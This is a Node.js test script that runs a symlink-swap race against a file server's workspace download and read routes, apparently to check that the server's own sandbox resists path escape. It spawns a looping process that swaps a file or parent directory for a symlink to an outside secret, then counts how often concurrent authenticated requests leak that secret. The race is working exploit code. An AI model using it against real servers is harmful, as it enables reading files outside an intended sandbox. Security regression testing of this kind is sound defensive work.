// Runs a reviewer-style symlink swap race against the live scratch server.
// node round2-race.cjs <apiBase> <workspaceId> <mode> <workspaceDir> <outsideDir> <token> <outJson>
// modes: file (final file swap), parent (parent dir swap), base-read (base read route parent swap)
const { spawn } = require("node:child_process");
const fs = require("node:fs");
const path = require("node:path");
const [API, WS, MODE, WORKSPACE, OUTSIDE, TOKEN, OUT] = process.argv.slice(2);
const DURATION_MS = 8000;
const CONCURRENCY = 12;

function resetDir(dir, fileContent) {
  fs.mkdirSync(dir, { recursive: true });
  for (const entry of fs.readdirSync(dir)) {
    fs.rmSync(path.join(dir, entry), { recursive: true, force: true });
  }
  if (fileContent !== undefined) {
    fs.writeFileSync(path.join(dir, "target.txt"), fileContent);
  }
}

const togglerCode =
  process.env.MODE === "file"
    ? `
      const fs = require("node:fs");
      const path = process.env.TARGET;
      const secret = process.env.OUTSIDE;
      for (;;) {
        try { fs.unlinkSync(path); } catch {}
        try { fs.symlinkSync(secret, path); } catch {}
        try { fs.unlinkSync(path); } catch {}
        try { fs.writeFileSync(path, "safe-content"); } catch {}
      }
    `
    : `
      const fs = require("node:fs");
      const target = process.env.TARGET;
      const backup = process.env.BACKUP;
      const outside = process.env.OUTSIDE;
      for (;;) {
        try { fs.unlinkSync(target); } catch {}
        try { fs.renameSync(backup, target); } catch {}
        try { fs.renameSync(target, backup); } catch {}
        try { fs.symlinkSync(outside, target); } catch {}
      }
    `;

(async () => {
  const workspaceAbs = path.resolve(WORKSPACE);
  const outsideAbs = path.resolve(OUTSIDE);
  const secret = MODE === "file" ? "outside-secret" : "outside-parent-secret";
  let endpoint;
  let togglerEnv;
  let cleanup;

  if (MODE === "file") {
    const racePath = path.join(workspaceAbs, "race.txt");
    const secretPath = path.join(outsideAbs, "secret.txt");
    fs.mkdirSync(outsideAbs, { recursive: true });
    fs.writeFileSync(secretPath, `${secret}\n`);
    fs.writeFileSync(racePath, "safe-content\n");
    endpoint = `/workspaces/${WS}/files/download?path=race.txt`;
    togglerEnv = { TARGET: racePath, OUTSIDE: secretPath };
    cleanup = () => {
      try { fs.unlinkSync(racePath); } catch {}
      fs.writeFileSync(racePath, "safe-content\n");
    };
  } else {
    const parent = path.join(workspaceAbs, "pdir");
    const realParent = path.join(workspaceAbs, "pdir-backup");
    const outsideParent = path.join(outsideAbs, "pdir-outside");
    for (const p of [parent, realParent]) {
      try { fs.unlinkSync(p); } catch {}
      try { fs.rmSync(p, { recursive: true, force: true }); } catch {}
    }
    resetDir(parent, "inside-safe\n");
    resetDir(outsideParent, `${secret}\n`);
    endpoint =
      MODE === "base-read"
        ? `/workspaces/${WS}/files/read?path=${encodeURIComponent("pdir/target.txt")}`
        : `/workspaces/${WS}/files/download?path=${encodeURIComponent("pdir/target.txt")}`;
    togglerEnv = { TARGET: parent, BACKUP: realParent, OUTSIDE: outsideParent };
    cleanup = () => {
      try { fs.unlinkSync(parent); } catch {}
      try { fs.renameSync(realParent, parent); } catch {}
    };
  }

  const toggler = spawn(process.execPath, ["-e", togglerCode], {
    env: { ...process.env, MODE, ...togglerEnv },
    stdio: "ignore",
  });
  const url = `${API}${endpoint}`;
  const deadline = Date.now() + DURATION_MS;
  const counts = { escaped: 0, safe: 0, denied: 0, missing: 0, other: 0, leakedOnError: 0 };
  let attempts = 0;
  let sample = null;
  try {
    await Promise.all(
      Array.from({ length: CONCURRENCY }, async () => {
        while (Date.now() < deadline) {
          attempts += 1;
          try {
            const res = await fetch(url, {
              headers: { Authorization: `Bearer ${TOKEN}` },
            });
            const text = await res.text();
            const leaked = text.includes(secret);
            if (res.status === 200 && leaked) {
              counts.escaped += 1;
              if (!sample) sample = { status: res.status, bytes: text.length, leaked: true };
            } else if (res.status === 200) counts.safe += 1;
            else if (res.status === 403) counts.denied += 1;
            else if (res.status === 404) counts.missing += 1;
            else counts.other += 1;
            if (res.status !== 200 && leaked) counts.leakedOnError += 1;
          } catch {
            counts.other += 1;
          }
        }
      })
    );
  } finally {
    toggler.kill("SIGKILL");
    await new Promise((resolve) => toggler.once("exit", resolve));
    cleanup();
  }

  const result = {
    command:
      "node round2-race.cjs <apiBase> <workspaceId> <mode> <workspaceDir> <outsideDir> <token> <outJson>",
    mode: MODE,
    endpoint: MODE === "file" ? "/workspaces/<id>/files/download?path=race.txt" : MODE === "parent" ? "/workspaces/<id>/files/download?path=pdir/target.txt" : "/workspaces/<id>/files/read?path=pdir/target.txt",
    durationMs: DURATION_MS,
    concurrency: CONCURRENCY,
    attempts,
    ...counts,
    sample,
  };
  fs.writeFileSync(OUT, JSON.stringify(result, null, 2) + "\n");
  console.log(JSON.stringify(result));
  const failed = MODE === "base-read" ? counts.escaped > 0 : counts.escaped > 0 || counts.leakedOnError > 0;
  process.exitCode = failed ? 1 : 0;
})();
